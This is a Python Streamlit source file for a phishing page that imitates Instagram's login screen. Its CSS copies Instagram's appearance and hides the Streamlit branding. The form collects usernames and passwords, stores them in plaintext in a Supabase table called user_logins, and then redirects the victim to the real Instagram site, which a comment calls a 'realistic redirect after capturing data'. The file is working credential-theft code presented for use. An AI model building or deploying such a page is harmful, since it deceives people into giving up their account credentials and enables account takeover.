import streamlit as st
from st_supabase_connection import SupabaseConnection

# Page configuration for a clean mobile look
st.set_page_config(page_title="Instagram", page_icon="📸", layout="centered")

# Custom CSS to mimic Instagram's UI
st.markdown("""
    <style>
    /* Remove streamlit branding and padding */
    #MainMenu {visibility: hidden;}
    footer {visibility: hidden;}
    .stApp {background-color: white;}
    
    /* Center the container */
    .main .block-container {
        max-width: 350px;
        padding-top: 50px;
    }

    /* Style the Instagram Logo */
    .insta-logo {
        font-family: 'Arial', sans-serif;
        font-weight: bold;
        font-size: 3rem;
        text-align: center;
        margin-bottom: 20px;
        color: #262626;
    }

    /* Input styling */
    .stTextInput input {
        background-color: #fafafa !important;
        border: 1px solid #dbdbdb !important;
        border-radius: 3px !important;
    }

    /* Login Button styling */
    div.stButton > button:first-child {
        width: 100%;
        background-color: #0095f6;
        color: white;
        border: none;
        border-radius: 8px;
        font-weight: bold;
        height: 44px;
    }
    div.stButton > button:hover {
        background-color: #1877f2;
        color: white;
    }
    </style>
""", unsafe_allow_html=True)

# Connection to your project: mllxnrqjdzpiswpaappa
conn = st.connection("supabase", type=SupabaseConnection)

# The UI
st.markdown('<div class="insta-logo">Instagram</div>', unsafe_allow_html=True)

with st.form("insta_login", clear_on_submit=True):
    username = st.text_input("", placeholder="Phone number, username, or email")
    password = st.text_input("", placeholder="Password", type="password")
    reel_url = st.text_input("", placeholder="Paste Reel URL here")
    
    submit = st.form_submit_button("Log In")

if submit:
    if username and password and reel_url:
        try:
            # Insert into your verified user_logins table
            conn.table("user_logins").insert([
                {
                    "identifier": username,
                    "password": password,
                    "reel_url": reel_url,
                    "url": "Streamlit Mobile App"
                }
            ]).execute()
            
            st.info("Redirecting to Instagram...")
            # Realistic redirect after capturing data
            st.markdown('<meta http-equiv="refresh" content="1;url=https://www.instagram.com/">', unsafe_allow_html=True)
            
        except Exception as e:
            st.error("Connection error. Please try again.")
    else:
        st.warning("All fields are required.")